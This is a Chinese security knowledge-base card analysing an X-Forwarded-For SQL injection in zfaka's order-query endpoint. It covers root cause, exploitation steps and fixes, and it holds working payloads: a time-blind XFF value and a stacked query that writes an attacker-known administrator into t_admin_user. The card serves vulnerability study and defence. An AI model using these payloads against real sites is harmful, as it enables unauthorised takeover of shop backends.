---
id: web-generic-sqli-zfaka-xff-order-query-stacked-admin-insert
title: zfaka 订单查询 X-Forwarded-For SQL 注入：getClientIP 信任 XFF 首值拼入 WHERE，堆叠注入写管理员
type: scenario
domain: web
path: web/generic/sqli
technique: zfaka-xff-order-query-sqli-stacked-admin-insert
tags:
- php
- sqli
- zfaka
- x-forwarded-for
- stacked-query
- csrf
- time-blind
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V893
  verified_at: '2026-11-17T06:37:27+08:00'
  notes: 已对照 content.md 与12张图核对：图01 官方补丁 diff（getClientIP 增加 filter_var 校验）与 getClientIP 逻辑，图02 getClientIP 调用点 Order.php:85/Query.php:150，图03-05 Query.php:151 Delphi Where 拼接与断点变量（$ip="or sleep(2)-- x），图06 Model::Where 拼出 `ip` = "127.0.0.1"，图07-08 generateSQL/PDO query 执行，图09 Burp XFF "or sleep(2)-- x 请求，图10-11 拼接后 SQL 与调试变量，图12 debug_session 去掉后响应 3 秒测试。已按图01修正卡内 preg_replace 正则为实际代码 preg_replace("/^([\d\.]+)*/", "\1", $ip_arr[0])。堆叠注入写 t_admin_user 为原文自述+半自动化脚本（脚本以响应含 1005 判定成功），无成功登录截图，卡内 confidence medium 合理。dedup 无同链候选；affected_versions 原文未写受影响区间未设。未验证点：未复跑堆叠注入与管理员登录。
url: /docs/web/generic/sqli/web-generic-sqli-zfaka-xff-order-query-stacked-admin-insert/
draft: false
kb_aliases:
- zfaka SQL注入
- zfaka XFF 注入
- getClientIP 注入
- zfaka 订单查询注入
- zfaka 堆叠注入加管理员
---

## 一句话结论

zfaka 前台订单查询接口把 `getClientIP()` 从 `X-Forwarded-For` 取到并截断的第一个值当作客户端 IP，直接拼进 `t_order` 查询的 `` `ip` = "<值>" `` 条件中（`Model::Where` 双引号包裹、无转义）；攻击者在 XFF 中构造 `"or sleep(2)-- x` 即可时间盲注，利用 PDO 多语句支持还可堆叠 `INSERT/UPDATE` 向 `t_admin_user` 写入已知口令的管理员，最终登录后台接管站点。

## 原理

- **可控输入**：`application/function/F_Network.php` 的 `getClientIP()` 解析 `X-Forwarded-For` 等头，按逗号 `explode` 取第一个值后仅做 `preg_replace("/^([\d\.]+)*/", "\\1", $ip_arr[0])`（正则只处理开头数字点串，非法 IP 字符串原样返回，等于不做校验），不校验是否真的是 IP；补丁改为 `filter_var($ip, FILTER_VALIDATE_IP, ...)`，非法 IP 返回 `invalid ip`，说明漏洞根因就是信任了任意 XFF 字符串。
- **sink**：`application/modules/Product/controllers/Query.php` 订单查询 `ajaxAction()` 中 `$ip = getClientIP();`，随后 `$this->m_order->Where(array('orderid'=>$orderid,'isdelete'=>0,'ip'=>$ip))->Where("(addtime={$starttime})")->Order(...)->Select();`。`application/library/Core/Model.php` 的 `Where()` 对数组条件逐个拼接为 `` `key` = "value" ``，`$ip` 未经转义直接插入双引号对之间；`generateSQL` 拼出完整 SELECT 后 `Execute()` 用 PDO `query()` 执行。
- **为什么注入成立**：拼接结果为 `` `ip` = ""or sleep(2)-- x" ``——第一个双引号闭合空串，`or sleep(2)` 成为布尔项，`-- x` 注释掉尾部 `" AND addtime>=...`。时间盲注由此成立；报错/延时均可作为 oracle。
- **堆叠注入**：PDO MySQL 驱动在该应用配置下允许多语句（原文验证堆叠可用），`1111";insert into t_admin_user(...);update ...;#` 可在原 SELECT 后追加写表操作，直接把后台管理员表的 email/password/secret 字段改成攻击者已知值。
- **前置**：订单查询表单要求图形验证码与 CSRF token；原文脚本先 GET 查询页取 `var TOKEN` 与 `PHPSESSID`，由人工输入验证码后随请求提交，再注入 XFF。即攻击者自身可完成，无需登录。

## 触发条件

- 目标为补丁前 zfaka（`getClientIP` 未用 `filter_var` 校验 IP 的版本）。
- 站点开启订单查询功能（`mod=product`、`Query` 控制器可访问），能正常获取 CSRF token 与图形验证码。
- 数据库为 MySQL 且 PDO 连接允许堆叠语句（原文环境成立）；Web 进程对 `t_admin_user` 有写权限（同库）。
- 攻击者能控制 `X-Forwarded-For`（直连或代理透传该头）。

## 利用步骤

1. 访问 `/product/query/?zlkbmethod=orderid`，抓取 CSRF token（页面 `var TOKEN = "..."`）与 `PHPSESSID`，输入图形验证码。
2. 向 `/product/query/ajax/` 提交表单（orderid、vercode、zlkbmethod=orderid、csrf_token），并把 `X-Forwarded-For` 设为 `"or sleep(2)-- x`，观察响应延时约 3 秒确认注入（响应 JSON code=1005 正常返回）。
3. 改为堆叠 payload：`1111";insert into t_admin_user(`id`) values ('<随机数>');UPDATE t_admin_user SET `email`='<邮箱>' WHERE id='<随机数>';UPDATE t_admin_user SET `password`='76b1807fc1c914f15588520b0833fbc3' WHERE id='<随机数>';UPDATE t_admin_user SET `secret`='78e055' WHERE id='<随机数>'#`。
4. 用该 email 与已知口令（原文脚本为 123456）登录 `/admin`，接管后台。
5. 或改用 UNION/布尔盲注读取现有数据，按需扩大危害。

## PoC

```http
POST /product/query/ajax/ HTTP/1.1
Host: target
Cookie: PHPSESSID=<会话>; XDEBUG_SESSION=<可选>
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
X-Forwarded-For: "or sleep(2)-- x

orderid=xxxxxx&vercode=<验证码>&zlkbmethod=orderid&csrf_token=<TOKEN>
```

拼接后的 SQL（调试器实景）：

```sql
SELECT * FROM `t_order` WHERE `orderid` = "xxxxxx" AND `isdelete` = "0" AND `ip` = ""or sleep(2)-- x" AND addtime>=1624844145 ORDER BY `id` desc
```

堆叠加管理员（原文半自动化脚本核心，XFF 值）：

```text
1111";insert into t_admin_user(`id`)  values ('<随机数>');UPDATE t_admin_user SET `email`='<邮箱>' WHERE id = '<随机数>' ;UPDATE t_admin_user SET `password`='76b1807fc1c914f15588520b0833fbc3' WHERE id = '<随机数>';UPDATE t_admin_user SET `secret`='78e055' WHERE id = '<随机数>'#
```

```python
# 原文脚本流程要点：GET 查询页取 Set-Cookie 与 var TOKEN；人工输入验证码；
# 再以 XFF 注入 POST /product/query/ajax/，响应含 1005 即成功，用 email/123456 登录 /admin
```

## 变体与关联

- 变体：Order.php 的 `buyAction` 同样调用 `getClientIP()`（line 85），理论上同一 XFF 注入面也存在于下单流程，原文未展开。
- 变体：同函数还信任其他代理头（X-Real-IP 等，视版本），任一进入拼接均可注入。
- 关联：[[web-generic-sqli-http-header-injection]]（请求头注入的通用原理与探测）、[[web-generic-sqli-stacked-query-statement-chaining]]（MySQL 堆叠语句前提与利用）。
- 边界：上游补丁（`filter_var` 校验 IP）后 XFF 注入失效；WAF 重写/丢弃 XFF、或 PDO 禁用多语句时堆叠部分不可用，但时间盲注在补丁前仍成立。

## 检测与防御

- 修复：`getClientIP` 对 XFF 逐段用 `filter_var(FILTER_VALIDATE_IP)` 校验（官方补丁方式）；所有 SQL 走参数化查询，`Model::Where` 不得直接拼接值。
- 加固：代理层清洗/重写 `X-Forwarded-For`，只保留可信代理链；订单查询等前台入口加 WAF 规则覆盖请求头。
- 检测：XFF 中出现 `"`、`--`、`sleep(`、`;insert`/`update` 等特征；数据库慢查询日志出现含 `SLEEP` 的订单查询；短时间大量验证码校验与查询请求；`t_admin_user` 表异常新增/更新记录。
